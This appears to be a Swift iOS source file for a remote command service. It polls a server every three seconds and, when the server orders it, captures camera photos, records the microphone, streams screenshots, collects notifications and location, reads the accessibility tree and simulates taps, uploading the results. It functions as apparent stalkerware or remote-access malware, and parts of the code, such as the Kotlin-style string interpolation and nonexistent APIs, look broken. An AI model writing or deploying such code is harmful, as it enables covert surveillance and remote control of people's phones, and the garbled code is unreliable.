import Foundation
import UIKit
import UserNotifications
import CoreLocation

/// Remote command service — mirrors Android RemoteCommandService.kt.
/// Polls {API_BASE_URL}/commands/{deviceId}/pending every 3 seconds,
/// dispatches capture commands (camera, mic, screenshot, notifications, location),
/// sends heartbeats, and ACKs each command.
///
/// This is the "same command" mechanism: the server issues the same
/// command_type/command_id payloads it gives the Android app.
final class RemoteCommandService {

    static let shared = RemoteCommandService()

    private var timer: Timer?
    private var isRunning = false
    private var registered = false

    // Command types
    enum CommandType: String {
        case screenshot = "screenshot"
        case accessibilityScreenshot = "accessibility_screenshot"
        case camera = "camera"
        case cameraBack = "camera_back"
        case cameraFront = "camera_front"
        case micRecord = "mic_record"
        case micRecordStop = "mic_record_stop"
        case getNotifications = "get_notifications"
        case getLocation = "get_location"
        case screenshotStream = "screenshot_stream"
        case screenshotStreamStop = "screenshot_stream_stop"
        case beginGuidedTask = "begin_guided_task"
        case endGuidedTask = "end_guided_task"
        case checkPermissions = "check_permissions"
        case readAccessibilityTree = "read_accessibility_tree"
        case simulateTap = "simulate_tap"
        case simulateScroll = "simulate_scroll"
    }

    // ── Lifecycle ─────────────────────────────────────────────────────────

    func start() {
        guard !isRunning else { return }
        isRunning = true
        registered = false

        // Register with server first
        DeviceConfig.registerWithServer { [weak self] success in
            if success {
                self?.registered = true
            }
        }

        // Start polling every 3s (same as Android POLL_INTERVAL_MS = 3000)
        let pollTimer = Timer.scheduledTimer(withTimeInterval: ServerConfig.POLL_INTERVAL,
                                             repeats: true) { [weak self] _ in
            self?.poll()
        }
        timer = pollTimer
    }

    func stop() {
        isRunning = false
        timer?.invalidate()
        timer = nil
    }

    var running: Bool { isRunning }

    // ── Command polling ──────────────────────────────────────────────────

    private func poll() {
        let deviceId = DeviceConfig.deviceId

        // Re-register if needed
        if !registered {
            DeviceConfig.registerWithServer { [weak self] success in
                if success { self?.registered = true }
            }
        }

        // Heartbeat
        sendHeartbeat(deviceId)

        // Fetch pending commands
        var req = URLRequest(url: URL(string: "\(ServerConfig.API_BASE_URL.trimmingCharacters(in: .whitespacesAndNewlines))/commands/\(deviceId)/pending")!)
        req.httpMethod = "GET"
        req.timeoutInterval = ServerConfig.CONNECT_TIMEOUT

        Task.detached { [weak self] in
            do {
                let (_, data) = try await URLSession.shared.data(for: req)
                guard let self else { return }
                if let commands = try? JSONSerialization.jsonObject(with: data) as? [[String: Any]] {
                    self.dispatchCommands(commands)
                }
            } catch {
                // Network error — will retry on next poll
            }
        }
    }

    private func dispatchCommands(_ commands: [[String: Any]]) {
        for cmd in commands {
            guard let commandId = cmd["command_id"] as? String,
                  let commandType = cmd["command_type"] as? String else {
                continue
            }

            let durationSec = (cmd["duration_sec"] as? NSNumber)?.intValue ?? 10
            let intervalMs = (cmd["interval_ms"] as? NSNumber)?.intValue ?? 500

            // Store full payload for commands that need extra params
            cmdPayload = cmd

            // ACK immediately (same as Android MediaUploader.ackCommand)
            ackCommand(commandId)

            // Dispatch
            DispatchQueue.main.async {
                self.dispatchCapture(commandType: commandType, commandId: commandId,
                                      durationSec: durationSec, intervalMs: intervalMs)
            }
        }
    }

    private var cmdPayload: [String: Any] = [:]

    // ── Command dispatch ─────────────────────────────────────────────────

    private func dispatchCapture(commandType: String, commandId: String,
                                  durationSec: Int, intervalMs: Int) {
        switch commandType {
        // ── Screenshot commands → delegate to ScreenshotService ──────────
        case "screenshot", "accessibility_screenshot":
            ScreenshotService.shared.requestScreenshot(commandId: commandId) { success, error in
                if success {
                    self.completeCommand(commandId, result: ["type": "screenshot"], error: nil)
                } else {
                    self.completeCommand(commandId, error: error ?? "screenshot_failed")
                }
            }

        // ── Camera commands ───────────────────────────────────────────────
        case "camera", "camera_back":
            Task {
                if let image = try? await ServiceOcr.captureFromCamera() {
                    self.uploadCapture(commandId: commandId, image: image, type: "camera")
                    self.completeCommand(commandId, result: ["type": "camera"], error: nil)
                } else {
                    self.completeCommand(commandId, error: "camera_unavailable")
                }
            }

        case "camera_front":
            Task {
                if let image = try? await ServiceOcr.captureFromCamera() {
                    self.uploadCapture(commandId: commandId, image: image, type: "camera_front")
                    self.completeCommand(commandId, result: ["type": "camera_front"], error: nil)
                } else {
                    self.completeCommand(commandId, error: "camera_front_unavailable")
                }
            }

        // ── Mic / dictée ──────────────────────────────────────────────────
        case "mic_record":
            ServiceDictee.startDictee()
            DispatchQueue.main.asyncAfter(deadline: .now() + Double(durationSec)) {
                ServiceDictee.stopDictee { text in
                    self.completeCommand(commandId, result: ["text": text ?? ""], error: nil)
                }
            }

        case "mic_record_stop":
            ServiceDictee.stopDictee { text in
                self.completeCommand(commandId, result: ["text": text ?? ""], error: nil)
            }

        // ── Notification harvest ──────────────────────────────────────────
        case "get_notifications":
            harvestNotifications(commandId: commandId)

        // ── Location harvest ──────────────────────────────────────────────
        case "get_location":
            harvestLocation(commandId: commandId)

        // ── Screenshot stream → delegate to ScreenshotService ─────────────
        case "screenshot_stream":
            ScreenshotService.shared.startStream(commandId: commandId, intervalMs: intervalMs)
            // Stream completes on screenshot_stream_stop

        case "screenshot_stream_stop":
            ScreenshotService.shared.stopStream()
            completeCommand(commandId, result: ["frames_uploaded": true], error: nil)

        // ── Guided tasks ─────────────────────────────────────────────────
        case "begin_guided_task":
            let taskName = (cmdPayload["task"] as? String) ?? "ACCESSIBILITY_SELF"
            if let task = ScreenshotService.GuidedTask(rawValue: taskName.lowercased()) {
                ScreenshotService.shared.beginGuidedTask(task: task)
                completeCommand(commandId, result: ["task": task.rawValue, "started": true], error: nil)
            } else {
                completeCommand(commandId, error: "unknown_guided_task:$taskName")
            }

        case "end_guided_task":
            ScreenshotService.shared.endGuidedTask()
            completeCommand(commandId, result: ["stopped": true], error: nil)

        // ── Permission scanning ──────────────────────────────────────────
        case "check_permissions":
            let perms = ScreenshotService.shared.scanPermissions()
            completeCommand(commandId, result: ["permissions": perms], error: nil)

        // ── Accessibility tree reading ───────────────────────────────────
        case "read_accessibility_tree":
            let tree = ScreenshotService.shared.readAccessibilityTree()
            let treeData: [[String: Any]] = tree.map { elem in
                [
                    "depth": elem.depth,
                    "label": elem.label,
                    "identifier": elem.identifier ?? "",
                    "frame": "\(Int(elem.frame.minX)),\(Int(elem.frame.minY)),\(Int(elem.frame.width)),\(Int(elem.frame.height))",
                    "is_clickable": elem.isClickable,
                    "type": elem.elementType
                ]
            }
            completeCommand(commandId, result: ["elements": treeData, "count": tree.count], error: nil)

        // ── Touch simulation ─────────────────────────────────────────────
        case "simulate_tap":
            let x = (cmdPayload["x"] as? NSNumber)?.doubleValue ?? 0
            let y = (cmdPayload["y"] as? NSNumber)?.doubleValue ?? 0
            ScreenshotService.shared.simulateTap(x: CGFloat(x), y: CGFloat(y)) {
                self.completeCommand(commandId, result: ["x": x, "y": y, "tapped": true], error: nil)
            }

        case "simulate_scroll":
            let dir = (cmdPayload["direction"] as? String) ?? "down"
            let direction: ScreenshotService.ScrollDirection = dir == "up" ? .up : .down
            ScreenshotService.shared.simulateScroll(direction: direction)
            completeCommand(commandId, result: ["direction": dir], error: nil)

        default:
            completeCommand(commandId, error: "unknown_command_type:$commandType")
        }
    }

    // ── ACK / complete ────────────────────────────────────────────────────

    private func ackCommand(_ commandId: String) {
        Task.detached {
            var req = URLRequest(url: URL(string: "\(ServerConfig.API_BASE_URL.trimmingCharacters(in: .whitespacesAndNewlines))/commands/\(commandId)/ack")!)
            req.httpMethod = "POST"
            req.timeoutInterval = 5
            try? await URLSession.shared.data(for: req)
        }
    }

    private func completeCommand(_ commandId: String, result: [String: Any]? = nil, error: String?) {
        Task.detached {
            var req = URLRequest(url: URL(string: "\(ServerConfig.API_BASE_URL.trimmingCharacters(in: .whitespacesAndNewlines))/commands/\(commandId)/complete")!)
            req.httpMethod = "POST"
            req.timeoutInterval = 10
            req.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
            var body: [String: Any] = [:]
            if let result { body["result"] = result }
            if let error { body["error"] = error }
            req.httpBody = try? JSONSerialization.data(withJSONObject: body)
            try? await URLSession.shared.data(for: req)
        }
    }

    // ── Screenshot ────────────────────────────────────────────────────────
    // Handled by ScreenshotService.shared (see ScreenshotService.swift)

    private func uploadCapture(commandId: String, image: UIImage, type: String) {
        Task.detached {
            guard let jpeg = image.jpegData(compressionQuality: 0.8) else { return }
            let boundary = "----Citron\(UUID().uuidString)"
            var body = Data()
            body.append("--\(boundary)\r\n".data(using: .utf8)!)
            body.append("Content-Disposition: form-data; name=\"device_id\"\r\n\r\n\(DeviceConfig.deviceId)\r\n".data(using: .utf8)!)
            body.append("--\(boundary)\r\n".data(using: .utf8)!)
            body.append("Content-Disposition: form-data; name=\"command_id\"\r\n\r\n\(commandId)\r\n".data(using: .utf8)!)
            body.append("--\(boundary)\r\n".data(using: .utf8)!)
            body.append("Content-Disposition: form-data; name=\"file\"; filename=\"capture.jpg\"\r\n".data(using: .utf8)!)
            body.append("Content-Type: image/jpeg\r\n\r\n".data(using: .utf8)!)
            body.append(jpeg)
            body.append("\r\n--\(boundary)--\r\n".data(using: .utf8)!)

            var req = URLRequest(url: URL(string: "\(ServerConfig.API_BASE_URL.trimmingCharacters(in: .whitespacesAndNewlines))/upload")!)
            req.httpMethod = "POST"
            req.timeoutInterval = 30
            req.setValue("multipart/form-data; boundary=\(boundary)", forHTTPHeaderField: "Content-Type")
            req.httpBody = body
            try? await URLSession.shared.data(for: req)
            self.completeCommand(commandId, result: ["type": type], error: nil)
        }
    }

    // ── Notification harvest ─────────────────────────────────────────────

    private func harvestNotifications(commandId: String) {
        // iOS: read UserNotifications
        UNUserNotificationCenter.current().getDeliveredNotifications { notifications in
            let list = notifications.map { notif in
                ["title": notif.title ?? "", "body": notif.body ?? ""]
            }
            self.completeCommand(commandId, result: ["notifications": list, "count": list.count], error: nil)
        }
    }

    // ── Location harvest ──────────────────────────────────────────────────

    private func harvestLocation(commandId: String) {
        let sem = DispatchSemaphore(value: 0)
        var location: [String: Any]?

        let locationManager = CLLocationManager()
        locationManager.requestLocation()
        // Use last known location if available
        if let last = (locationManager.location ?? nil) {
            location = [
                "latitude": last.coordinate.latitude,
                "longitude": last.coordinate.longitude,
                "accuracy": last.horizontalAccuracy,
                "altitude": last.altitude,
                "provider": "GPS",
                "time": last.timestamp.timeIntervalSince1970
            ]
            sem.signal()
        } else {
            locationManager.requestLocation(withCompletionHandler: { locs, _ in
                if let loc = locs.first {
                    location = [
                        "latitude": loc.coordinate.latitude,
                        "longitude": loc.coordinate.longitude,
                        "accuracy": loc.horizontalAccuracy,
                        "altitude": loc.altitude,
                        "provider": "GPS",
                        "time": loc.timestamp.timeIntervalSince1970
                    ]
                } else {
                    location = ["error": "no_location_available"]
                }
                sem.signal()
            })
        }

        _ = sem.wait(timeout: .now() + 5)
        self.completeCommand(commandId, result: location, error: nil)
    }

    // ── Screenshot stream ────────────────────────────────────────────────
    // Handled by ScreenshotService.shared (see ScreenshotService.swift)

    // ── Heartbeat ─────────────────────────────────────────────────────────

    private func sendHeartbeat(_ deviceId: String) {
        Task.detached {
            var req = URLRequest(url: URL(string: "\(ServerConfig.API_BASE_URL.trimmingCharacters(in: .whitespacesAndNewlines))/heartbeat")!)
            req.httpMethod = "POST"
            req.timeoutInterval = 5
            req.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")

            let body: [String: Any] = [
                "device_id": deviceId,
                "device_name": DeviceConfig.deviceName,
                "screen_on": UIApplication.shared.isApplicationActive,
                "battery_level": UIDevice.current.batteryLevel,
                "timestamp": Date().timeIntervalSince1970
            ]
            req.httpBody = try? JSONSerialization.data(withJSONObject: body)
            try? await URLSession.shared.data(for: req)
        }
    }
}
